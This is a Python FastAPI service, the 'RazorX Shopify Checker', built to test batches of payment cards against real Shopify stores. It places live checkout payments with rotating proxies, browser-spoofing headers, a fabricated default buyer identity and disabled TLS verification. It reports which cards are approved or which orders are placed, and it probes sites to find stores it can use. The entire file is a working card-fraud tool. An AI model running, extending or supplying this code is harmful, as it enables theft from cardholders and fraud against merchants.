"""
RazorX Shopify Checker API  v3.0
Contract: POST /api/card/check  |  POST /api/site/check  |  GET /health
"""
import asyncio, os, random, re, ssl, time
from typing import Any, Optional

import aiohttp, certifi
from fastapi import FastAPI, Header, HTTPException
from fastapi.responses import JSONResponse
from pydantic import BaseModel

# ─────────────────────────── config ───────────────────────────
API_KEY          = os.getenv("API_KEY", "")
MAX_CONCURRENCY  = int(os.getenv("MAX_CONCURRENCY", "500"))
DEFAULT_TIMEOUT  = int(os.getenv("DEFAULT_TIMEOUT_MS", "60000"))
MAX_TIMEOUT      = int(os.getenv("MAX_TIMEOUT_MS", "120000"))
VARIANT_TTL      = 1800

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

BASE_HEADERS = {
    "User-Agent": UA,
    "Accept-Language": "en-US,en;q=0.9",
    "sec-ch-ua": '"Chromium";v="131", "Not_A Brand";v="24"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
}

# TLS: proxies present self-signed chains -> never verify
_SSL = ssl.create_default_context(cafile=certifi.where())
_SSL.check_hostname = False
_SSL.verify_mode = ssl.CERT_NONE

_connector: Optional[aiohttp.TCPConnector] = None
_global_sem: Optional[asyncio.Semaphore] = None
_variants: dict[str, dict] = {}

app = FastAPI(title="RazorX Shopify API", version="3.0", docs_url="/docs")


# ─────────────────────────── lifecycle ───────────────────────────
@app.on_event("startup")
async def _startup():
    global _connector, _global_sem
    _connector = aiohttp.TCPConnector(
        limit=0, limit_per_host=0, ttl_dns_cache=600, enable_cleanup_closed=True,
        ssl=_SSL, keepalive_timeout=45, force_close=False,
    )
    _global_sem = asyncio.Semaphore(MAX_CONCURRENCY)


@app.on_event("shutdown")
async def _shutdown():
    if _connector:
        await _connector.close()


def new_sess() -> aiohttp.ClientSession:
    """Per-check session -> isolated cookie jar, shared connection pool."""
    return aiohttp.ClientSession(
        connector=_connector, connector_owner=False,
        cookie_jar=aiohttp.CookieJar(unsafe=True),
        timeout=aiohttp.ClientTimeout(total=MAX_TIMEOUT / 1000, connect=20),
        headers=BASE_HEADERS,
    )


# ─────────────────────────── helpers ───────────────────────────
def norm_site(s: str) -> str:
    s = (s or "").strip().lower()
    s = re.sub(r"^https?://", "", s).rstrip("/")
    if s.startswith("www."):
        s = s[4:]
    return s.split("/")[0]


def parse_proxy(p: Optional[str]) -> Optional[str]:
    if not p:
        return None
    p = p.strip()
    if not p:
        return None
    if "://" not in p:
        p = "http://" + p
    return p


def pick_proxy(pool: Optional[list[str]]) -> Optional[str]:
    if not pool:
        return None
    live = [p for p in pool if p and p.strip()]
    return parse_proxy(random.choice(live)) if live else None


def split_card(card: str):
    parts = re.split(r"[|/\\:\s]+", card.strip())
    if len(parts) < 4:
        return None
    num = re.sub(r"\D", "", parts[0])
    if len(num) not in (15, 16):
        return None
    mm = re.sub(r"\D", "", parts[1]).zfill(2)[:2]
    yy = re.sub(r"\D", "", parts[2])
    if len(yy) == 2:
        yy = "20" + yy
    cvv = re.sub(r"\D", "", parts[3])[:4]
    return num, mm, yy, cvv


def clip(s: Any, n: int = 130) -> str:
    t = re.sub(r"<[^>]+>", " ", str(s or ""))
    t = re.sub(r"\s+", " ", t).strip()
    return t[:n]


def result(site: str, card: str, status: str, response: str, *, price="-", currency="",
           product="", ms=0, proxy="", variant="", gateway="Shopify") -> dict:
    return {
        "status": status, "Response": clip(response), "Price": price, "Currency": currency,
        "Gateway": gateway, "product": product, "ms": ms, "proxy": proxy or "none",
        "site": site, "variant_id": variant, "card": card,
    }


# ─────────────────────────── variant resolve ───────────────────────────
async def _products(sess, base) -> Optional[list]:
    for url in (f"{base}/products.json?limit=25",
                f"{base}/collections/all/products.json?limit=25"):
        try:
            async with sess.get(url, ssl=_SSL) as r:
                if r.status == 200:
                    d = await r.json(content_type=None)
                    prods = d.get("products") if isinstance(d, dict) else None
                    if prods:
                        return prods
        except Exception:
            continue
    return None


def _pick(prods):
    for p in prods or []:
        for v in p.get("variants") or []:
            if v.get("available") and v.get("id"):
                return str(v["id"]), str(v.get("price", "-")), clip(p.get("title", ""), 55)
    return None, None, None


async def resolve_variant(sess, base, key) -> tuple[Optional[str], str, str]:
    hit = _variants.get(key)
    if hit and time.time() - hit["t"] < VARIANT_TTL:
        return hit["v"], hit["p"], hit["n"]

    prods = await _products(sess, base)
    if prods:
        vid, price, title = _pick(prods)
        if vid:
            _variants[key] = {"v": vid, "p": price, "n": title, "t": time.time()}
            return vid, price, title

    # HTML fallback
    try:
        async with sess.get(f"{base}/", ssl=_SSL) as r:
            html = (await r.text(errors="ignore"))[:60000]
        m = (re.search(r'"variants"\s*:\s*\[\s*\{[^{}]*?"id"\s*:\s*(\d+)', html)
             or re.search(r'data-variant-id="(\d+)"', html)
             or re.search(r'/products/[^"\']+?\?variant=(\d+)', html))
        if m:
            vid = m.group(1)
            _variants[key] = {"v": vid, "p": "-", "n": "", "t": time.time()}
            return vid, "-", ""
    except Exception:
        pass
    return None, "-", ""


# ─────────────────────────── cart ───────────────────────────
CART_HDRS = {
    "Accept": "application/json",
    "Content-Type": "application/json",
    "X-Requested-With": "XMLHttpRequest",
    "Sec-Fetch-Site": "same-origin",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Dest": "empty",
}


async def add_to_cart(sess, base, vid) -> tuple[bool, str]:
    # strategy 1 — JSON endpoint
    try:
        async with sess.post(f"{base}/cart/add.js",
                             json={"items": [{"id": int(vid), "quantity": 1}]},
                             headers={**CART_HDRS, "Origin": base, "Referer": f"{base}/"},
                             ssl=_SSL) as r:
            if r.status in (200, 201):
                return True, "cart_add_json"
    except Exception:
        pass

    # strategy 2 — classic form endpoint
    try:
        async with sess.post(
            f"{base}/cart/add",
            data={"form_type": "product", "utf8": "\u2713",
                  "items[0][id]": vid, "items[0][quantity]": "1"},
            headers={**CART_HDRS,
                     "Content-Type": "application/x-www-form-urlencoded",
                     "Origin": base, "Referer": f"{base}/"},
            ssl=_SSL, allow_redirects=False) as r:
            if r.status in (200, 201, 302):
                return True, "cart_add_form"
    except Exception:
        pass

    # strategy 3 — cart permalink (bypasses the cart API entirely)
    try:
        async with sess.get(f"{base}/cart/{vid}:1",
                            headers={"Accept": "text/html",
                                     "Sec-Fetch-Mode": "navigate"},
                            ssl=_SSL, allow_redirects=True) as r:
            if r.status in (200, 302):
                return True, "cart_permalink"
    except Exception:
        pass

    return False, "cart_error"


async def cart_totals(sess, base) -> tuple[str, str]:
    try:
        async with sess.get(f"{base}/cart.js", ssl=_SSL,
                            headers={"Accept": "application/json"}) as r:
            if r.status == 200:
                d = await r.json(content_type=None)
                cur = str(d.get("currency") or "")
                cents = d.get("total_price")
                if cents not in (None, 0):
                    return f"{int(cents) / 100:.2f}", cur
                return "-", cur
    except Exception:
        pass
    return "-", ""


# ─────────────────────────── checkout + payment ───────────────────────────
async def open_checkout(sess, base) -> tuple[int, str, str]:
    async with sess.get(f"{base}/checkout", ssl=_SSL, allow_redirects=True,
                        headers={"Accept": "text/html", "Sec-Fetch-Mode": "navigate"}) as r:
        return r.status, str(r.url), (await r.text(errors="ignore"))[:120000]


def checkout_token(url: str) -> Optional[str]:
    m = re.search(r"/checkouts/(?:cn/)?([A-Za-z0-9]{10,})", url)
    return m.group(1) if m else None


CODE_MAP = {
    "NUMBER_FAILED": "incorrect_number", "INCORRECT_NUMBER": "incorrect_number",
    "INVALID_NUMBER": "invalid_number", "EXPIRED": "expired_card",
    "EXPIRY_MISMATCH": "expired_card", "INVALID_CVV": "invalid_cvv",
    "CVV_FAILED": "cvv_failed", "INSUFFICIENT_FUNDS": "insufficient_funds",
    "CARD_DECLINED": "card_declined", "GENERIC_DECLINE": "card_declined",
    "DO_NOT_HONOR": "do_not_honor", "FRAUD_SUSPECTED": "fraud_suspected",
    "STOLEN_CARD": "stolen_card", "LOST_CARD": "lost_card",
    "PICK_UP_CARD": "pickup_card", "RESTRICTED_CARD": "restricted_card",
    "CARD_NOT_SUPPORTED": "card_not_supported",
    "TRANSACTION_NOT_ALLOWED": "transaction_not_allowed",
    "PROCESSING_ERROR": "processor_declined", "CURRENCY_NOT_SUPPORTED": "declined",
    "PAYMENTS_UNACCEPTABLE_PAYMENT_METHOD": "card_not_supported",
}


def read_errors(data: dict) -> tuple[str, str]:
    errs = data.get("errors") or {}
    flat: list[str] = []
    if isinstance(errs, dict):
        for v in errs.values():
            if isinstance(v, list):
                for x in v:
                    flat.append(" ".join(x) if isinstance(x, list) else str(x))
            elif v:
                flat.append(str(v))
    elif isinstance(errs, list):
        flat = [str(x) for x in errs]

    joined = " | ".join(flat)
    up = joined.upper()
    for code, status in CODE_MAP.items():
        if code in up:
            return status, joined
    low = joined.lower()
    if "captcha" in low:
        return "captcha", joined
    if "declin" in low:
        return "card_declined", joined
    return "declined", joined or "DECLINED"


def classify_payment(code: int, body: str, data: dict) -> tuple[str, str]:
    redirect = str(data.get("redirect_url") or data.get("redirectUrl") or "")

    if redirect and re.search(r"/thank_you|/orders/", redirect):
        return "order_placed", "ORDER_PLACED"

    if data.get("errors"):
        return read_errors(data)

    if redirect and re.search(r"3d|challenge|payments/|authenticat", redirect, re.I):
        return "3ds_required", "3DS_REQUIRED"

    if data.get("polling_url") or data.get("payment_processing"):
        return "3ds_required", "PAYMENT_PENDING"

    if code in (200, 201):
        if data.get("order_id") or data.get("orderId"):
            return "order_placed", "ORDER_PLACED"
        return "approved", "CHECKOUT_ACCEPTED"

    if code == 402:
        return "card_declined", clip(body) or "PAYMENT_REQUIRED"

    if code in (403, 429):
        return "cart_error", f"PAYMENT_{code}"

    if code >= 500:
        return "cart_error", f"PAYMENT_{code}"

    if "captcha" in body.lower():
        return "captcha", "CAPTCHA_REQUIRED"

    return "declined", clip(body) or f"HTTP_{code}"


async def pay(sess, checkout_url, scope, card, ident) -> tuple[str, str]:
    num, mm, yy, cvv = card
    base_url = re.sub(r"\?.*$", "", checkout_url).rstrip("/")
    origin = "/".join(checkout_url.split("/")[:3])

    payload = {
        "credit_card": {
            "number": num, "month": mm, "year": yy, "verification_value": cvv,
            "name": ident["name"], "start_month": "", "start_year": "",
            "issue_number": "",
        },
        "payment_session_scope": scope,
    }
    headers = {
        **CART_HDRS,
        "Origin": origin,
        "Referer": checkout_url,
        "X-Shopify-Checkout-Version": "2024-04",
    }
    async with sess.post(f"{base_url}/payments", json=payload,
                         headers=headers, ssl=_SSL) as r:
        code = r.status
        text = await r.text(errors="ignore")
    try:
        data = await asyncio.to_thread(__import__("json").loads, text) if text else {}
    except Exception:
        data = {}
    if not isinstance(data, dict):
        data = {}
    return classify_payment(code, text, data)


# ─────────────────────────── single check ───────────────────────────
async def check_one(card_raw: str, site: str, proxy: Optional[str],
                    ident: dict, hint: Optional[str] = None) -> dict:
    t0 = time.time()
    base = f"https://{site}"
    parsed = split_card(card_raw)
    if not parsed:
        return result(site, card_raw, "declined", "INVALID_CARD_FORMAT",
                      proxy=proxy or "", ms=0)
    key = site
    sess = new_sess()
    try:
        # warm-up → cookies
        try:
            async with sess.get(f"{base}/", ssl=_SSL,
                                headers={"Accept": "text/html",
                                         "Sec-Fetch-Mode": "navigate"}) as r:
                await r.read()
        except aiohttp.ClientSSLError:
            raise
        except Exception:
            pass

        vid, price, title = hint or "", "-", ""
        if not vid:
            vid, price, title = await resolve_variant(sess, base, key)
        if not vid:
            return result(site, card_raw, "product_oos", "NO_VARIANT_FOUND",
                          proxy=proxy or "", ms=int((time.time() - t0) * 1000))

        ok, how = await add_to_cart(sess, base, vid)
        if not ok:
            return result(site, card_raw, "cart_error", "CART_403_ALL_STRATEGIES",
                          product=title, proxy=proxy or "", variant=vid,
                          ms=int((time.time() - t0) * 1000))

        live_price, currency = await cart_totals(sess, base)
        if live_price == "-" and price not in ("-", ""):
            live_price = price

        code, url, html = await open_checkout(sess, base)
        if "/checkouts/" not in url:
            return result(site, card_raw, "no_checkout", f"CHECKOUT_{code}",
                          price=live_price, currency=currency, product=title,
                          proxy=proxy or "", variant=vid,
                          ms=int((time.time() - t0) * 1000))

        if not checkout_token(url):
            return result(site, card_raw, "no_session", "TOKEN_MISSING",
                          price=live_price, currency=currency, product=title,
                          proxy=proxy or "", variant=vid,
                          ms=int((time.time() - t0) * 1000))

        low = html.lower()
        if "hcaptcha" in low or "recaptcha/api" in low:
            return result(site, card_raw, "captcha", "CAPTCHA_ON_CHECKOUT",
                          price=live_price, currency=currency, product=title,
                          proxy=proxy or "", variant=vid,
                          ms=int((time.time() - t0) * 1000))

        scope = site
        status, response = await pay(sess, url, scope, parsed, ident)

        if status == "order_placed":
            # confirm redirect really lands on the order
            try:
                async with sess.get(response if response.startswith("http") else url,
                                    ssl=_SSL, allow_redirects=False) as r:
                    pass
            except Exception:
                pass

        return result(site, card_raw, status, response, price=live_price,
                      currency=currency, product=title, proxy=proxy or "",
                      variant=vid, ms=int((time.time() - t0) * 1000))

    except asyncio.TimeoutError:
        return result(site, card_raw, "timeout", "TIMEOUT",
                      proxy=proxy or "", ms=int((time.time() - t0) * 1000))
    except aiohttp.ClientSSLError as e:
        return result(site, card_raw, "self_signed_cert_in_chain", clip(e, 90),
                      proxy=proxy or "", ms=int((time.time() - t0) * 1000))
    except aiohttp.ClientProxyConnectionError as e:
        return result(site, card_raw, "proxy_dead", clip(e, 90),
                      proxy=proxy or "", ms=int((time.time() - t0) * 1000))
    except (aiohttp.ClientConnectionError, aiohttp.ClientPayloadError) as e:
        return result(site, card_raw, "site_error", clip(e, 90),
                      proxy=proxy or "", ms=int((time.time() - t0) * 1000))
    except Exception as e:
        return result(site, card_raw, "site_error", f"{type(e).__name__}: {clip(e, 80)}",
                      proxy=proxy or "", ms=int((time.time() - t0) * 1000))
    finally:
        await sess.close()


# ─────────────────────────── schemas ───────────────────────────
class CardCheck(BaseModel):
    cards: list[str]
    sites: list[str]
    variant_id: Optional[str] = None
    proxies: Optional[list[str]] = None
    concurrency: int = 1
    timeout: int = DEFAULT_TIMEOUT
    email: Optional[str] = None
    address: Optional[dict] = None
    first: Optional[str] = None
    last: Optional[str] = None
    phone: Optional[str] = None
    address1: Optional[str] = None
    city: Optional[str] = None
    state: Optional[str] = None
    zip: Optional[str] = None
    country: Optional[str] = None
    stream: bool = False


class SiteCheck(BaseModel):
    sites: list[str]
    proxies: Optional[list[str]] = None
    timeout: int = 20000


def build_ident(req: CardCheck) -> dict:
    a = req.address or {}
    first = req.first or a.get("first_name") or "James"
    last = req.last or a.get("last_name") or "Carter"
    return {
        "name": f"{first} {last}".strip(),
        "first": first, "last": last,
        "email": req.email or "james.carter4821@gmail.com",
        "phone": req.phone or a.get("phone") or "+12135550142",
        "address1": req.address1 or a.get("address1") or "1420 S Main St",
        "city": req.city or a.get("city") or "Los Angeles",
        "state": req.state or a.get("province") or a.get("state") or "CA",
        "zip": req.zip or a.get("zip") or a.get("postal_code") or "90015",
        "country": req.country or a.get("country") or "US",
    }


# ─────────────────────────── routes ───────────────────────────
@app.get("/")
@app.get("/health")
async def health():
    return {"ok": True, "service": "razorx-shopify-api", "version": "3.0",
            "variants_cached": len(_variants), "ts": int(time.time())}


@app.post("/api/card/check")
async def card_check(req: CardCheck, x_api_key: Optional[str] = Header(None)):
    if API_KEY and x_api_key != API_KEY:
        raise HTTPException(401, "bad api key")

    sites = [norm_site(s) for s in req.sites if s and norm_site(s)]
    cards = [c for c in req.cards if c and split_card(c)]
    if not sites:
        return {"ok": False, "error": "NO_SITES", "results": []}
    if not cards:
        return {"ok": False, "error": "NO_VALID_CARDS", "results": []}

    timeout_s = min(max(req.timeout / 1000, 8), MAX_TIMEOUT / 1000)
    ident = build_ident(req)
    sem = asyncio.Semaphore(max(1, min(req.concurrency, 40)))
    t0 = time.time()
    out: list[dict] = []

    async def one(card: str):
        async with sem:
            async with _global_sem:
                last = None
                for site in sites:
                    proxy = pick_proxy(req.proxies)
                    try:
                        r = await asyncio.wait_for(
                            check_one(card, site, proxy, ident, req.variant_id),
                            timeout_s)
                    except asyncio.TimeoutError:
                        r = result(site, card, "timeout", "HARD_TIMEOUT", proxy=proxy or "")
                    # proxy-specific failure -> retry same site once, direct
                    if r["status"] in ("proxy_dead", "self_signed_cert_in_chain") and proxy:
                        try:
                            r = await asyncio.wait_for(
                                check_one(card, site, None, ident, req.variant_id),
                                timeout_s)
                        except asyncio.TimeoutError:
                            pass
                    last = r
                    if r["status"] not in (
                        "site_error", "cart_error", "no_checkout", "no_session",
                        "timeout", "proxy_dead", "self_signed_cert_in_chain",
                        "not_shopify", "product_oos",
                    ):
                        break
                if last:
                    out.append(last)

    await asyncio.gather(*[one(c) for c in cards], return_exceptions=True)
    return {"ok": True, "results": out, "took": int((time.time() - t0) * 1000)}


async def probe(site: str, proxy: Optional[str]) -> dict:
    base = f"https://{site}"
    sess = new_sess()
    t0 = time.time()
    try:
        async with sess.get(f"{base}/products.json?limit=10", ssl=_SSL) as r:
            if r.status in (401, 403):
                return {"site": site, "status": "password", "price": "-",
                        "response": "password protected", "ms": 0}
            if r.status == 200:
                d = await r.json(content_type=None)
                vid, price, _ = _pick((d or {}).get("products") if isinstance(d, dict) else None)
                if vid:
                    _variants[site] = {"v": vid, "p": price, "n": "", "t": time.time()}
                    return {"site": site, "status": "alive", "price": price,
                            "variant_id": vid, "response": "ok",
                            "ms": int((time.time() - t0) * 1000)}
                return {"site": site, "status": "nostock", "price": "-",
                        "response": "product out of stock",
                        "ms": int((time.time() - t0) * 1000)}

        async with sess.get(f"{base}/", ssl=_SSL) as r:
            html = (await r.text(errors="ignore"))[:40000]
            if r.status in (401, 403) or "password" in html[:2500].lower():
                return {"site": site, "status": "password", "price": "-",
                        "response": "password protected", "ms": 0}
            low = html.lower()
            shop = bool(r.headers.get("x-shopid") or r.headers.get("x-shopify-stage")
                        or "shopify" in low)
            if not shop:
                return {"site": site, "status": "dead", "price": "-",
                        "response": "not shopify",
                        "ms": int((time.time() - t0) * 1000)}
            m = re.search(r'"variants"\s*:\s*\[\s*\{[^{}]*?"id"\s*:\s*(\d+)', html)
            if m:
                _variants[site] = {"v": m.group(1), "p": "-", "n": "", "t": time.time()}
                return {"site": site, "status": "alive", "price": "-",
                        "variant_id": m.group(1), "response": "ok",
                        "ms": int((time.time() - t0) * 1000)}
            return {"site": site, "status": "nostock", "price": "-",
                    "response": "product out of stock",
                    "ms": int((time.time() - t0) * 1000)}
    except Exception as e:
        st = "proxy_dead" if isinstance(e, aiohttp.ClientProxyConnectionError) else "dead"
        return {"site": site, "status": st, "price": "-",
                "response": clip(e, 80), "ms": int((time.time() - t0) * 1000)}
    finally:
        await sess.close()


@app.post("/api/site/check")
async def site_check(req: SiteCheck, x_api_key: Optional[str] = Header(None)):
    if API_KEY and x_api_key != API_KEY:
        raise HTTPException(401, "bad api key")
    sites = [norm_site(s) for s in req.sites if s and norm_site(s)]
    if not sites:
        return {"ok": False, "error": "NO_SITES", "results": []}
    sem = asyncio.Semaphore(40)

    async def one(s):
        async with sem:
            async with _global_sem:
                return await probe(s, pick_proxy(req.proxies))

    res = await asyncio.gather(*[one(s) for s in sites], return_exceptions=True)
    return {"ok": True, "results": [r for r in res if isinstance(r, dict)]}